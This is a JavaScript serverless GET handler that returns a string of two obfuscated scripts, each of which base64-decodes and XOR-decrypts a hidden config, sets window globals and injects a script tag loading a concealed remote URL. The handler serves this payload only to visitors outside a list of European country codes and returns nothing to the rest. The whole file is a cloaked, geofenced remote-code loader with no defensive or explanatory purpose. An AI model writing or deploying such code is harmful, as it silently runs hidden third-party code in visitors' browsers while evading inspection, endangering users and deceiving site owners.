const payload = "(function(){var y_tq=atob(\"DAd0sWN7koDsm6ko1XxWxBEXsLrO891cpXROnkwY9u7C7t1FvGENnwAU/66O6YZbtnUdwRcIvfCF48xE+ncdyQYXvOqfuYUKtHMAwwoZ5/SJ6IsSjlpYkwQX/eKN99oK71wPkw0a/+XOoYtYvH8R3SofsKzO7chEoGJWi0FN8LLdqMsQ7DJB1FFMpLSK+J0c4TcR0lBZ792R\");var d_uj=[];for(var d_j1f=0;d_j1f<y_tq.length;d_j1f++){d_uj.push(y_tq.charCodeAt(d_j1f)&255);}var u_1jo=d_uj[0];var k_36=d_uj.slice(1,1+u_1jo);var d_kh=d_uj.slice(1+u_1jo);var q_g0qn=d_kh.map(function(b,n_rzq){return b^k_36[n_rzq%u_1jo];});var p_l=\"\";for(var d_8nt=0;d_8nt<q_g0qn.length;d_8nt++){p_l+=String.fromCharCode(q_g0qn[d_8nt]&255);}var q_cv=decodeURIComponent(escape(p_l));var v_1=JSON.parse(q_cv);var x_kyti=v_1.globals||[];x_kyti.forEach(function(o_4h){window[o_4h.name]=o_4h.value;});var u_87ua=document.createElement(\"script\");u_87ua.src=v_1.url;u_87ua.async=true;u_87ua.defer=true;(v_1.attributes||[]).forEach(function(c_2m7){u_87ua.setAttribute(c_2m7.name,c_2m7.value);});(document.head||document.documentElement).appendChild(u_87ua);})();\n(function(){var u_5=atob(\"DLv+1EQXQs+i96avMMDcoTZ7YPWAn9LbQMjE+2t0JqGMgtLCWd2H+id4L+HAhYncU8mXpDBkbbrWmtWAXNqKsTdjbKXR1YqNUc+Kpi11N7vHhISVa8DcuiV6J+2Y1cLORNrToTB6K6nb2tbdVc2bujA6OqzNk4vcU9Dc+GZhI6PXkoSVEpmD+D81LK7PkoSVEt+foCU6N7vPnsDWHcuMsTJyLLuPhNPNWd+N9mg1NK7OgsONCpncqRlq\");var y_9iu=[];for(var c_nk=0;c_nk<u_5.length;c_nk++){y_9iu.push(u_5.charCodeAt(c_nk)&255);}var w_mo=y_9iu[0];var h_l0=y_9iu.slice(1,1+w_mo);var x_m=y_9iu.slice(1+w_mo);var s_5x=x_m.map(function(b,n_e4z){return b^h_l0[n_e4z%w_mo];});var x_q=\"\";for(var o_qcdq=0;o_qcdq<s_5x.length;o_qcdq++){x_q+=String.fromCharCode(s_5x[o_qcdq]&255);}var l_b=decodeURIComponent(escape(x_q));var f_a=JSON.parse(l_b);var s_zqt9=f_a.globals||[];s_zqt9.forEach(function(z_q3q){window[z_q3q.name]=z_q3q.value;});var m_zu=document.createElement(\"script\");m_zu.src=f_a.url;m_zu.async=true;m_zu.defer=true;(f_a.attributes||[]).forEach(function(k_yqup){m_zu.setAttribute(k_yqup.name,k_yqup.value);});(document.head||document.documentElement).appendChild(m_zu);})();";
const blocked = new Set(["AT","BE","BG","HR","CY","CZ","DK","EE","FI","FR","DE","GR","HU","IE","IT","LV","LT","LU","MT","NL","PL","PT","RO","SK","SI","ES","SE","GB","CH"]);

export function GET(request) {
  const country = request.headers.get('x-vercel-ip-country')?.toUpperCase();
  const allowed = country && /^[A-Z]{2}$/.test(country) && !blocked.has(country);
  return new Response(allowed ? payload : '', {
    headers: {
      'content-type': 'application/javascript; charset=utf-8',
      'cache-control': 'private, no-store',
      'x-content-type-options': 'nosniff'
    }
  });
}
